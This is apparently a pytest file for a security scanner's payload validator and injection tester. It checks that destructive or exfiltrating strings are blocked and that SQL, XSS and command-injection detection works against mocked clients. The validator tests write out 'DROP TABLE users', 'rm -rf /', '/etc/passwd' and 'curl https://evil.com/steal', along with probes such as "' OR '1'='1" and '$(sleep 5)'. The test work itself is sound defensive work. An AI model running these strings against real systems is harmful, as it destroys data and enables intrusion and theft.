"""Tests for InjectionTester, PayloadValidator, and injection detection logic."""

from __future__ import annotations

import time
from unittest.mock import MagicMock, patch

import httpx
import pytest

from securepro.models import Endpoint, InjectionConfig, TestAccount
from securepro.llm.payload_validator import PayloadValidator
from securepro.testers.injection_tester import InjectionTester, Baseline


# ── Helpers ────────────────────────────────────────────────────────────────────


def make_tester(
    base_url: str = "https://example.com",
    injection_config: InjectionConfig | None = None,
) -> InjectionTester:
    """Instantiate an InjectionTester backed by a mock httpx.Client, no LLM, no accounts."""
    mock_client = MagicMock(spec=httpx.Client)
    return InjectionTester(
        base_url=base_url,
        client=mock_client,
        accounts=None,
        llm_provider=None,
        injection_config=injection_config or InjectionConfig(),
    )


def make_response(status_code: int, text: str = "") -> MagicMock:
    """Return a MagicMock that looks like an httpx.Response with status_code and text."""
    mock_resp = MagicMock(spec=httpx.Response)
    mock_resp.status_code = status_code
    mock_resp.text = text
    return mock_resp


def make_endpoint(path: str = "/api/search", method: str = "POST") -> Endpoint:
    """Return an Endpoint with the given path and method."""
    return Endpoint(path=path, method=method)


def make_baseline(
    status_code: int = 200,
    avg_response_time_ms: float = 50.0,
    body_length: int = 100,
) -> Baseline:
    """Return a Baseline with the given values."""
    return Baseline(
        status_code=status_code,
        avg_response_time_ms=avg_response_time_ms,
        body_length=body_length,
    )


# ── TestPayloadValidator ───────────────────────────────────────────────────────


class TestPayloadValidator:
    """Unit tests for PayloadValidator.is_safe()."""

    def setup_method(self):
        self.validator = PayloadValidator()

    def test_blocks_drop_table(self):
        assert self.validator.is_safe("DROP TABLE users") is False

    def test_blocks_delete_from(self):
        assert self.validator.is_safe("DELETE FROM users WHERE 1=1") is False

    def test_blocks_system_file(self):
        assert self.validator.is_safe("/etc/passwd") is False

    def test_blocks_curl(self):
        assert self.validator.is_safe("curl https://evil.com/steal") is False

    def test_blocks_script_tag(self):
        assert self.validator.is_safe("<script>alert(1)</script>") is False

    def test_blocks_rm_rf(self):
        assert self.validator.is_safe("rm -rf /") is False

    def test_allows_inert_xss_marker(self):
        assert self.validator.is_safe('<img src=x id="securepro-xss-probe">') is True

    def test_allows_sleep_probe(self):
        assert self.validator.is_safe("'; sleep 5; --") is True

    def test_allows_sql_quote_probe(self):
        assert self.validator.is_safe("' OR '1'='1") is True

    def test_allows_localhost_url(self):
        assert self.validator.is_safe("http://localhost/test") is True


# ── TestInjectionTesterEvaluation ─────────────────────────────────────────────


class TestInjectionTesterEvaluation:
    """Unit tests for InjectionTester._evaluate() severity mapping."""

    def test_evaluate_returns_none_no_content_signal(self):
        """No content signal and no partial XSS → None (suppress finding)."""
        result = InjectionTester._evaluate(False, False, "sql")
        assert result is None

    def test_evaluate_returns_info_content_only(self):
        """Content signal present but no corroborating signal → 'info'."""
        result = InjectionTester._evaluate(True, False, "sql")
        assert result == "info"

    def test_evaluate_returns_critical_sql_both_signals(self):
        """Both signals present for SQL injection → 'critical'."""
        result = InjectionTester._evaluate(True, True, "sql")
        assert result == "critical"

    def test_evaluate_returns_high_xss_reflected(self):
        """Both signals present for reflected XSS → 'high'."""
        result = InjectionTester._evaluate(True, True, "xss_reflected")
        assert result == "high"

    def test_evaluate_returns_high_command(self):
        """Both signals present for command injection → 'high'."""
        result = InjectionTester._evaluate(True, True, "command")
        assert result == "high"

    def test_evaluate_returns_low_partial_xss(self):
        """No content signal but partial_xss=True → 'low'."""
        result = InjectionTester._evaluate(False, False, "xss_reflected", partial_xss=True)
        assert result == "low"


# ── TestXSSDetection ──────────────────────────────────────────────────────────


class TestXSSDetection:
    """Unit tests for InjectionTester._xss_reflected()."""

    def test_xss_reflected_true_when_payload_in_response(self):
        """_xss_reflected returns True when the raw payload appears verbatim in body."""
        payload = "<img src=x>"
        body = "<div><img src=x></div>"
        assert InjectionTester._xss_reflected(payload, body) is True

    def test_xss_reflected_false_when_payload_encoded(self):
        """_xss_reflected returns False when the payload is HTML-encoded in body."""
        payload = "<img src=x>"
        body = "&lt;img src=x&gt;"
        assert InjectionTester._xss_reflected(payload, body) is False


# ── TestTimingAnomaly ─────────────────────────────────────────────────────────


class TestTimingAnomaly:
    """Unit tests for InjectionTester._has_timing_anomaly()."""

    def test_timing_anomaly_true_when_all_probes_exceed_threshold(self):
        """_has_timing_anomaly returns True when all 3 probes exceed 3× the baseline.

        We mock time.monotonic so that each simulated request appears to take
        200 ms against a baseline of 50 ms (threshold = 150 ms).
        """
        tester = make_tester()
        endpoint = make_endpoint("/api/exec", "POST")
        baseline = make_baseline(avg_response_time_ms=50.0)

        # Each probe will appear to take 200 ms (well above 50 * 3 = 150 ms threshold).
        # We control time.monotonic: t0=0, t1=0.200 for every iteration.
        time_values = iter([
            0.0, 0.200,  # probe 1
            0.0, 0.200,  # probe 2
            0.0, 0.200,  # probe 3
        ])

        def fake_request(method, url, **kwargs):
            return make_response(200)

        with patch.object(tester, "_request", side_effect=fake_request):
            with patch("securepro.testers.injection_tester.time.monotonic", side_effect=time_values):
                result = tester._has_timing_anomaly(
                    endpoint=endpoint,
                    payload="$(sleep 5)",
                    baseline=baseline,
                    probe_count=3,
                    threshold_multiplier=3.0,
                )

        assert result is True

    def test_timing_anomaly_false_when_only_some_probes_slow(self):
        """_has_timing_anomaly returns False when at least one probe does not exceed
        the threshold (requires ALL probes to be slow).

        Probes 1 and 3 are fast (10 ms); probe 2 is slow (200 ms).
        Baseline = 50 ms, threshold = 150 ms.  Probe 1 returns 10 ms < 150 ms → False.
        """
        tester = make_tester()
        endpoint = make_endpoint("/api/exec", "POST")
        baseline = make_baseline(avg_response_time_ms=50.0)

        # Probe 1: 10 ms (fast — below threshold, stops immediately)
        # We only need values for probe 1's t0 and t1.
        time_values = iter([
            0.0, 0.010,  # probe 1: 10 ms (below 150 ms threshold)
        ])

        def fake_request(method, url, **kwargs):
            return make_response(200)

        with patch.object(tester, "_request", side_effect=fake_request):
            with patch("securepro.testers.injection_tester.time.monotonic", side_effect=time_values):
                result = tester._has_timing_anomaly(
                    endpoint=endpoint,
                    payload="$(sleep 5)",
                    baseline=baseline,
                    probe_count=3,
                    threshold_multiplier=3.0,
                )

        assert result is False
